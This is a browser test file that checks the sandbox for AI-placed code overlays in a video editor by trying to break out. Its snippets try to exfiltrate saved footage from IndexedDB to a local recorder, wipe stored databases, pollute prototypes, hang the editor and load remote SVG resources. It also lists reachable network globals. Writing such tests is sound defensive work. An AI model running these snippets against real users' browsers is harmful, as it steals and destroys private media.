import { expect, test, type Page } from "@playwright/test";
import { readState, seek } from "./helpers";
import { canary, openBridged, probe, readBits, runOverlay, bitsCode, type Bridge, type Mcp } from "./audit-lib";

/**
 * Attack tests for the overlay sandbox (apps/web/src/agent-bridge/overlay-sandbox.ts),
 * in real Chrome. Each test is one of the five guarantees:
 *
 *   nothing in       S1, S5, S9   the code sees only t, params and size
 *   nothing out      S2, S3, S10, S11, S12   no network by any route; only pixels come back
 *   no storage       S3, S4, S13
 *   cannot hang      S7, S8, S14
 *   deterministic    S6, S15
 *
 * The sandbox returns pixels only, so probes answer by drawing one white bar
 * per check that came out true (audit-lib bitsCode). Everything "on the
 * network" is a recorder on a free loopback port that also counts bare TCP
 * connections, so a preconnect or DNS prefetch would show.
 */

const REACH = [
  "fetch",
  "XMLHttpRequest",
  "WebSocket",
  "importScripts",
  "indexedDB",
  "caches",
  "BroadcastChannel",
  "Worker",
  "postMessage",
  "EventSource",
  "WebTransport",
  "FontFace",
  "setInterval",
  "setTimeout",
  "navigator",
  "location",
  "Request",
  "WebAssembly",
  "SharedWorker",
  "MessageChannel",
  "RTCPeerConnection",
  "localStorage",
  "sessionStorage",
  "document",
  "parent",
  "top",
  "opener",
  "crypto",
  "performance",
  "OffscreenCanvas",
  "createImageBitmap",
  "Blob",
  "URL",
  "queueMicrotask",
];

async function withBridge(page: Page, work: (bridge: Bridge) => Promise<void>): Promise<void> {
  const bridge = await openBridged(page);
  try {
    await work(bridge);
  } finally {
    await bridge.close();
  }
}

/** Record counts and blob bytes of everything this origin has saved in IndexedDB, read by the page itself. */
const savedBlobs = (page: Page) =>
  page.evaluate(async () => {
    let records = 0;
    let bytes = 0;
    for (const info of await indexedDB.databases()) {
      const db = await new Promise<IDBDatabase>((resolve, reject) => {
        const request = indexedDB.open(info.name!);
        request.onsuccess = () => resolve(request.result);
        request.onerror = () => reject(request.error);
      });
      for (const store of Array.from(db.objectStoreNames)) {
        const all = await new Promise<Array<{ blob?: Blob }>>((resolve) => {
          const request = db.transaction(store).objectStore(store).getAll();
          request.onsuccess = () => resolve(request.result);
          request.onerror = () => resolve([]);
        });
        for (const item of all) {
          if (item?.blob instanceof Blob) {
            records += 1;
            bytes += item.blob.size;
          }
        }
      }
      db.close();
    }
    return { records, bytes };
  });

/** A check that is true when `name` can be reached from overlay code by any spelling. */
const reachable = (name: string) =>
  `(function () {
    var seen = false;
    try { seen = seen || eval("typeof " + ${JSON.stringify(name)}) !== "undefined"; } catch (error) {}
    try { seen = seen || typeof self[${JSON.stringify(name)}] !== "undefined"; } catch (error) {}
    try { seen = seen || typeof globalThis[${JSON.stringify(name)}] !== "undefined"; } catch (error) {}
    try { var p = Object.getPrototypeOf(self); while (p) { if (Object.getOwnPropertyDescriptor(p, ${JSON.stringify(name)}) && typeof p[${JSON.stringify(name)}] !== "undefined") seen = true; p = Object.getPrototypeOf(p); } } catch (error) {}
    try { seen = seen || typeof (0, eval)("this")[${JSON.stringify(name)}] !== "undefined"; } catch (error) {}
    try { seen = seen || typeof Function("return this")()[${JSON.stringify(name)}] !== "undefined"; } catch (error) {}
    return seen;
  })()`;

const lit = (names: string[], bits: boolean[]) => names.filter((_, index) => bits[index]);

/** An overlay that tries `attempt` (statements; `at` is the recorder origin) and draws nothing. */
const attemptCode = (attempt: string, origin: string) => `function (t, params, size) {
  var at = ${JSON.stringify(origin)};
  try { ${attempt} } catch (error) {}
  return '<svg xmlns="http://www.w3.org/2000/svg" width="' + size.width + '" height="' + size.height + '"></svg>';
}`;

/** An overlay whose returned SVG itself tries to load from the recorder. */
const svgAttempt = (inner: (origin: string) => string, origin: string) => `function (t, params, size) {
  return ${JSON.stringify(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="640" height="360">${inner(origin)}<rect width="10" height="10" fill="#fff"/></svg>`)};
}`;

async function placeAndRender(mcp: Mcp, code: string): Promise<string> {
  const run = await runOverlay(mcp, code);
  return run.placed.text;
}

test.describe("overlay sandbox", () => {
  test.setTimeout(180_000);

  test("S1 no network, storage, messaging or page global is reachable from overlay code", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const result = await probe(page, mcp, REACH.map(reachable));
      expect(result.placed.text, result.placed.text).toMatch(/^Done/);
      expect(result.drawn, "the probe frame was drawn").toBe(true);
      const open = lit(REACH, result.bits);
      console.log(`[S1] reachable from overlay code: ${JSON.stringify(open)}`);
      expect(open).toEqual([]);
    });
  });

  test("S2 overlay code cannot reach the network by any script route", async ({ page }) => {
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        const routes: Record<string, string> = {
          xhr: `var x = new XMLHttpRequest(); x.open("GET", at + "/xhr"); x.send();`,
          fetch: `fetch(at + "/fetch");`,
          websocket: `new WebSocket(at.replace("http", "ws") + "/websocket");`,
          eventsource: `new EventSource(at + "/eventsource");`,
          importScripts: `importScripts(at + "/importscripts");`,
          dynamicImport: `import(at + "/dynamic-import").catch(function () {});`,
          cache: `caches.open("a").then(function (c) { return c.add(at + "/cache-add"); });`,
          nestedWorker: `new Worker(URL.createObjectURL(new Blob(["fetch('" + at + "/nested-worker')"])));`,
          nestedWorkerData: `new Worker("data:text/javascript,fetch('" + at + "/nested-worker-data')");`,
          sharedWorker: `new SharedWorker(at + "/shared-worker");`,
          fontFace: `new FontFace("a", "url(" + at + "/font)").load();`,
          sendBeacon: `navigator.sendBeacon(at + "/beacon", "x");`,
          webTransport: `new WebTransport(at.replace("http", "https") + "/wt");`,
          rtc: `var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:" + at.split(":")[2] }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); });`,
          constructorFetch: `(function(){}).constructor("return this")().fetch(at + "/constructor-fetch");`,
          deleteThenFetch: `delete self.fetch; self.fetch(at + "/fetch-after-delete");`,
          protoFetch: `var p = Object.getPrototypeOf(self); while (p) { if (p.fetch) p.fetch(at + "/proto-fetch"); p = Object.getPrototypeOf(p); }`,
          navigate: `self.location.href = at + "/navigate";`,
          open: `self.open(at + "/window-open");`,
          image: `var i = new Image(); i.src = at + "/image";`,
        };
        const replies: string[] = [];
        for (const [name, attempt] of Object.entries(routes)) {
          replies.push(`${name}: ${(await placeAndRender(mcp, attemptCode(attempt, out.origin))).slice(0, 60)}`);
        }
        await page.waitForTimeout(4_000);
        const arrived = [...new Set(out.hits.map((hit) => `${hit.method} ${hit.url}`))];
        console.log(`[S2] replies: ${JSON.stringify(replies)}`);
        console.log(`[S2] reached the recorder: ${JSON.stringify(arrived)}; TCP connections: ${out.connections()}`);
        expect(arrived).toEqual([]);
        expect(out.connections()).toBe(0);
      });
    } finally {
      await out.close();
    }
  });

  test("S3 overlay code cannot read saved footage and send it out", async ({ page }) => {
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        await expect.poll(async () => (await savedBlobs(page)).records, { timeout: 15_000 }).toBeGreaterThan(0);
        const result = await probe(page, mcp, [
          `typeof indexedDB !== "undefined" && typeof indexedDB.databases === "function"`,
        ]);
        await placeAndRender(mcp, attemptCode(`
          function done(request) { return new Promise(function (ok, no) { request.onsuccess = function () { ok(request.result); }; request.onerror = function () { no(request.error); }; }); }
          function send(path, data) { var x = new XMLHttpRequest(); x.open("POST", at + path); x.send(data); }
          (async function () {
            var list = [];
            for (var info of await indexedDB.databases()) {
              var db = await done(indexedDB.open(info.name));
              for (var store of Array.from(db.objectStoreNames)) {
                var all = await done(db.transaction(store).objectStore(store).getAll());
                list.push(info.name + "/" + store + ": " + all.length);
                for (var item of all) if (item && item.blob) send("/footage", item.blob);
              }
            }
            send("/inventory", JSON.stringify(list));
          })();`, out.origin));
        await page.waitForTimeout(4_000);
        console.log(`[S3] indexedDB listable: ${result.bits[0]}; recorder hits: ${out.hits.length}`);
        expect(result.drawn).toBe(true);
        expect(result.bits[0], "storage cannot be listed").toBe(false);
        expect(out.hits.filter((hit) => hit.url === "/footage").length, "no footage leaves").toBe(0);
        expect(out.hits.find((hit) => hit.url === "/inventory"), "no inventory leaves").toBeUndefined();
      });
    } finally {
      await out.close();
    }
  });

  test("S4 overlay code cannot delete saved footage", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      await expect.poll(async () => (await savedBlobs(page)).records, { timeout: 15_000 }).toBeGreaterThan(0);
      const before = await savedBlobs(page);
      await placeAndRender(mcp, attemptCode(`
        function done(request) { return new Promise(function (ok, no) { request.onsuccess = function () { ok(request.result); }; request.onerror = function () { no(request.error); }; }); }
        (async function () {
          for (var info of await indexedDB.databases()) {
            indexedDB.deleteDatabase(info.name);
            var db = await done(indexedDB.open(info.name));
            for (var store of Array.from(db.objectStoreNames)) db.transaction(store, "readwrite").objectStore(store).clear();
          }
        })();
        caches.keys().then(function (keys) { keys.forEach(function (key) { caches.delete(key); }); });`, "http://127.0.0.1:9"));
      await page.waitForTimeout(2_000);
      const after = await savedBlobs(page);
      console.log(`[S4] saved footage before: ${JSON.stringify(before)} after: ${JSON.stringify(after)}`);
      expect(after).toEqual(before);
    });
  });

  test("S5 overlay code cannot talk to the editor page or another overlay", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      await page.evaluate(() => {
        (window as { __overlayHeard?: unknown[] }).__overlayHeard = [];
        const channel = new BroadcastChannel("openreel-linked-composition");
        channel.onmessage = (event) => (window as unknown as { __overlayHeard: unknown[] }).__overlayHeard.push(event.data);
        window.addEventListener("message", (event) => {
          if (JSON.stringify(event.data ?? "").includes("audit-hello")) (window as unknown as { __overlayHeard: unknown[] }).__overlayHeard.push(event.data);
        });
      });
      await placeAndRender(mcp, attemptCode(`
        try { new BroadcastChannel("openreel-linked-composition").postMessage({ type: "audit-hello" }); } catch (e) {}
        try { self.postMessage({ type: "audit-hello" }); } catch (e) {}
        try { (0, eval)("this").postMessage({ type: "audit-hello" }); } catch (e) {}
        try { parent.postMessage("audit-hello", "*"); } catch (e) {}`, "http://127.0.0.1:9"));
      await page.waitForTimeout(1_500);
      const heard = await page.evaluate(() => (window as { __overlayHeard?: unknown[] }).__overlayHeard ?? []);
      console.log(`[S5] the editor heard from the overlay: ${JSON.stringify(heard)}`);
      expect(heard).toEqual([]);
    });
  });

  test("S6 one overlay cannot change what itself or another overlay renders later", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      // The first overlay tries every way to leave something behind.
      const first = await runOverlay(mcp, attemptCode(`
        self.__left = 1;
        Math.__left = 1;
        Object.prototype.__left = 1;
        Array.prototype.join = function () { return "HIJACKED"; };
        String.prototype.indexOf = function () { return 0; };
        self.onmessage = function () {};
        self.addEventListener("message", function () {});`, "http://127.0.0.1:9"));
      expect(first.placed.text).toMatch(/^Done/);
      const later = await probe(page, mcp, [
        `typeof self.__left !== "undefined"`,
        `typeof Math.__left !== "undefined"`,
        `({}).__left !== undefined`,
        `[1, 2].join("-") !== "1-2"`,
        `"abc".indexOf("z") !== -1`,
        `true`,
      ]);
      console.log(`[S6] leftovers seen by the next overlay: ${JSON.stringify(later.bits)}`);
      expect(later.drawn).toBe(true);
      expect(later.bits).toEqual([false, false, false, false, false, true]);
      const broken = await mcp.call("create_code_overlay", { start: 0, duration: 5, code: "this is not javascript" });
      console.log(`[S6] reply for code that is not JavaScript: ${broken.text}`);
      expect(broken.text).toMatch(/^Not done/);
    });
  });

  test("S7 an endless loop is cut off, the overlay shows as failed, and the editor stays usable", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const started = Date.now();
      const looping = mcp.call("create_code_overlay", { start: 0, duration: 5, code: "function () { while (true) {} }" });
      await page.waitForTimeout(200);
      const asked = Date.now();
      await seek(page, 2);
      const answeredIn = Date.now() - asked;
      expect((await readState(page)).playhead).toBeCloseTo(2, 1);
      const reply = await looping;
      console.log(`[S7] reply after ${Date.now() - started}ms: ${reply.text}; editor answered mid-loop in ${answeredIn}ms`);
      expect(reply.text).toMatch(/took too long/);
      expect(answeredIn).toBeLessThan(1_000);
      const next = await probe(page, mcp, ["true"]);
      expect(next.bits).toEqual([true]);
    });
  });

  test("S8 nothing an overlay starts keeps running after its frame", async ({ page }) => {
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        await placeAndRender(mcp, attemptCode(`
          setInterval(function () { fetch(at + "/tick"); }, 100);
          Promise.resolve().then(function loop() { fetch(at + "/micro"); return Promise.resolve().then(loop); });`, out.origin));
        await page.waitForTimeout(6_000);
        console.log(`[S8] requests after the frame returned: ${out.hits.length}; connections: ${out.connections()}`);
        expect(out.hits.length).toBe(0);
        expect(out.connections()).toBe(0);
      });
    } finally {
      await out.close();
    }
  });

  test("S9 the code gets only t, params, size and the drawing kit", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const placed = await mcp.call("create_code_overlay", {
        start: 0,
        duration: 5,
        params: { word: "hello", n: 3 },
        code: bitsCode([
          `argc === 4`,
          `t === 0`,
          `params.word === "hello" && params.n === 3 && Object.keys(params).length === 2`,
          `size.width === 640 && size.height === 360`,
          `typeof project === "undefined" && typeof useProjectStore === "undefined" && typeof window === "undefined"`,
          `Object.keys(self).length === 0`,
        ], "var argc = arguments.length;"),
      });
      const id = /Placed (\S+)/.exec(placed.text)?.[1] ?? "";
      const shown = await mcp.call("render_overlay_frames", { id, times: [0] });
      const result = await readBits(page, shown.images[0] ?? "", 6);
      console.log(`[S9] ${placed.text}; inputs as expected: ${JSON.stringify(result.bits)}; own global names visible: ${!result.bits[5]}`);
      expect(result.drawn).toBe(true);
      expect(result.bits.slice(0, 5)).toEqual([true, true, true, true, true]);
    });
  });

  test("S10 the SVG an overlay returns cannot load anything", async ({ page }) => {
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        const loads: Record<string, (at: string) => string> = {
          image: (at) => `<image href="${at}/svg-image" width="10" height="10"/>`,
          xlinkImage: (at) => `<image xlink:href="${at}/svg-xlink" width="10" height="10"/>`,
          cssImport: (at) => `<style>@import url("${at}/css-import");</style>`,
          cssBackground: (at) => `<style>rect { fill: url("${at}/css-fill#x"); }</style>`,
          font: (at) => `<style>@font-face { font-family: a; src: url("${at}/font"); } text { font-family: a; }</style><text y="20">a</text>`,
          use: (at) => `<use href="${at}/use#x"/>`,
          foreignObject: (at) => `<foreignObject width="10" height="10"><div xmlns="http://www.w3.org/1999/xhtml"><img src="${at}/fo-img"/><iframe src="${at}/fo-iframe"></iframe><link rel="stylesheet" href="${at}/fo-css"/><link rel="dns-prefetch" href="${at}"/><link rel="preconnect" href="${at}"/></div></foreignObject>`,
          script: (at) => `<script href="${at}/svg-script"></script><script>fetch("${at}/svg-inline-script")</script>`,
          anchor: (at) => `<a href="${at}/anchor"><rect width="5" height="5"/></a>`,
          filter: (at) => `<filter id="f"><feImage href="${at}/feimage"/></filter><rect width="5" height="5" filter="url(#f)"/>`,
        };
        const replies: string[] = [];
        for (const [name, make] of Object.entries(loads)) {
          replies.push(`${name}: ${(await placeAndRender(mcp, svgAttempt(make, out.origin))).slice(0, 40)}`);
        }
        await page.waitForTimeout(4_000);
        console.log(`[S10] replies: ${JSON.stringify(replies)}`);
        console.log(`[S10] reached the recorder: ${JSON.stringify(out.hits.map((hit) => hit.url))}; TCP connections: ${out.connections()}`);
        expect(out.hits).toEqual([]);
        expect(out.connections()).toBe(0);
      });
    } finally {
      await out.close();
    }
  });

  test("S11 the sandbox frame itself has no network, no same-origin access, and no way to navigate the editor", async ({ page }) => {
    const out = await canary();
    try {
      await withBridge(page, async ({ mcp }) => {
        const url = page.url();
        // Start a job and, while its iframe exists, read its attributes and policy from the editor.
        const pending = mcp.call("create_code_overlay", { start: 0, duration: 5, code: bitsCode(["true"]) });
        const frame = await page.waitForSelector("iframe[data-testid=overlay-sandbox]", { state: "attached", timeout: 10_000 });
        const attributes = await frame.evaluate((element) => ({
          sandbox: element.getAttribute("sandbox"),
          policy: /Content-Security-Policy" content="([^"]+)"/.exec(element.getAttribute("srcdoc") ?? "")?.[1] ?? "",
          sameOrigin: (() => { try { return Boolean((element as HTMLIFrameElement).contentDocument); } catch { return false; } })(),
        }));
        await pending;
        console.log(`[S11] sandbox="${attributes.sandbox}" editor can read its document: ${attributes.sameOrigin}; policy: ${attributes.policy}`);
        expect(attributes.sandbox).toBe("allow-scripts");
        expect(attributes.sameOrigin).toBe(false);
        expect(attributes.policy).toContain("default-src 'none'");
        expect(attributes.policy).toContain("connect-src 'none'");
        expect(attributes.policy).toContain("frame-src 'none'");
        expect(page.url()).toBe(url);
        expect(out.connections()).toBe(0);
      });
    } finally {
      await out.close();
    }
  });

  test("S12 the error text is the only text that leaves, capped and on one line", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const placed = await mcp.call("create_code_overlay", { start: 0, duration: 5, code: `function () { throw new Error("line one\\nline two " + "x".repeat(5000)); }` });
      console.log(`[S12] ${placed.text.length} characters: ${placed.text.slice(0, 120)}…`);
      expect(placed.text).toMatch(/^Not done/);
      expect(placed.text.includes("\n")).toBe(false);
      expect(placed.text.length).toBeLessThan(500);
    });
  });

  test("S13 the sandbox has no storage of its own or the editor's", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const names = ["indexedDB", "caches", "localStorage", "sessionStorage", "OPFS (navigator.storage)", "cookieStore", "document.cookie"];
      const result = await probe(page, mcp, [
        reachable("indexedDB"),
        reachable("caches"),
        reachable("localStorage"),
        reachable("sessionStorage"),
        `typeof navigator !== "undefined" && typeof navigator.storage !== "undefined"`,
        reachable("cookieStore"),
        `typeof document !== "undefined"`,
      ]);
      expect(result.drawn).toBe(true);
      console.log(`[S13] storage reachable: ${JSON.stringify(lit(names, result.bits))}`);
      expect(lit(names, result.bits)).toEqual([]);
      // And nothing written in one overlay is there in the next.
      await placeAndRender(mcp, attemptCode(`try { indexedDB.open("left-behind"); } catch (e) {} try { self.name = "left-behind"; } catch (e) {}`, "http://127.0.0.1:9"));
      const next = await probe(page, mcp, [`self.name === "left-behind"`]);
      expect(next.bits).toEqual([false]);
    });
  });

  test("S14 slow code is stopped at load and per frame; a failed overlay draws nothing and playback and export go on", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      // A function that hangs while it is being built, not while it runs.
      const atLoad = await mcp.call("create_code_overlay", { start: 0, duration: 5, code: `(function () { while (true) {} })()` });
      console.log(`[S14] hang while loading: ${atLoad.text}`);
      expect(atLoad.text).toMatch(/^Not done.*too long/);
      // A huge SVG is refused, not drawn.
      const huge = await mcp.call("create_code_overlay", { start: 0, duration: 5, code: `function () { return '<svg xmlns="http://www.w3.org/2000/svg">' + "<g/>".repeat(1000000) + '</svg>'; }` });
      console.log(`[S14] huge SVG: ${huge.text}`);
      expect(huge.text).toMatch(/^Not done/);
      // An overlay that starts failing after a second is placed (as a saved project could hold it), then played.
      await page.evaluate(async () => {
        const store = (window as unknown as { __openreelE2E: { project: { getState(): { executeAction(action: unknown): Promise<unknown>; project: { codeOverlays?: unknown[] } } } } }).__openreelE2E.project;
        await store.getState().executeAction({
          type: "codeOverlay/setAll",
          id: "audit-late-fail",
          timestamp: Date.now(),
          params: { overlays: [...(store.getState().project.codeOverlays ?? []), { id: "late-fail", start: 0, duration: 4, code: "function (t) { if (t > 1) while (true) {} return '<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>'; }", params: {} }] },
        });
      });
      const asked = Date.now();
      await seek(page, 2.5);
      await page.waitForTimeout(1_500);
      await seek(page, 0.5);
      expect((await readState(page)).playhead).toBeCloseTo(0.5, 1);
      const listed = await mcp.call("list_code_overlays");
      const why = await mcp.call("read_overlay_error", { id: "late-fail" });
      console.log(`[S14] editor answered in ${Date.now() - asked}ms; list: ${listed.text}; error: ${why.text}`);
      expect(listed.text).toMatch(/late-fail .*FAILED/);
      expect(why.text).toMatch(/too long/);
      await expect(page.locator('[data-timeline-item-id="late-fail"]')).toHaveAttribute("aria-label", /failed/);
    });
  });

  test("S15 time and randomness are fixed: the same frame always draws the same", async ({ page }) => {
    await withBridge(page, async ({ mcp }) => {
      const bitsOfRandom = Array.from({ length: 16 }, (_, bit) => `((r >>> ${bit}) & 1) === 1`);
      const checks = [
        ...bitsOfRandom,
        `Date.now() === 946684800000`,
        `new Date().getTime() === 946684800000`,
        `typeof performance === "undefined" || performance.now() === t * 1000`,
        `Object.isFrozen(Math)`,
      ];
      const setup = `var r = Math.floor(Math.random() * 65536);`;
      const one = await probe(page, mcp, checks, setup, 1.5);
      // The same overlay, rendered again in a new sandbox, at the same time and at another.
      const again = await mcp.call("render_overlay_frames", { id: one.id, times: [1.5, 2.5] });
      const two = await readBits(page, again.images[0] ?? "", checks.length);
      const other = await readBits(page, again.images[1] ?? "", checks.length);
      console.log(`[S15] random bits at 1.5s: ${one.bits.slice(0, 16).map(Number).join("")} then ${two.bits.slice(0, 16).map(Number).join("")}; at 2.5s: ${other.bits.slice(0, 16).map(Number).join("")}; clock checks: ${JSON.stringify(one.bits.slice(16))}`);
      expect(one.drawn && two.drawn).toBe(true);
      expect(one.bits.slice(0, 16), "same overlay, same frame, same randomness").toEqual(two.bits.slice(0, 16));
      expect(one.bits.slice(16)).toEqual([true, true, true, true]);
    });
  });
});
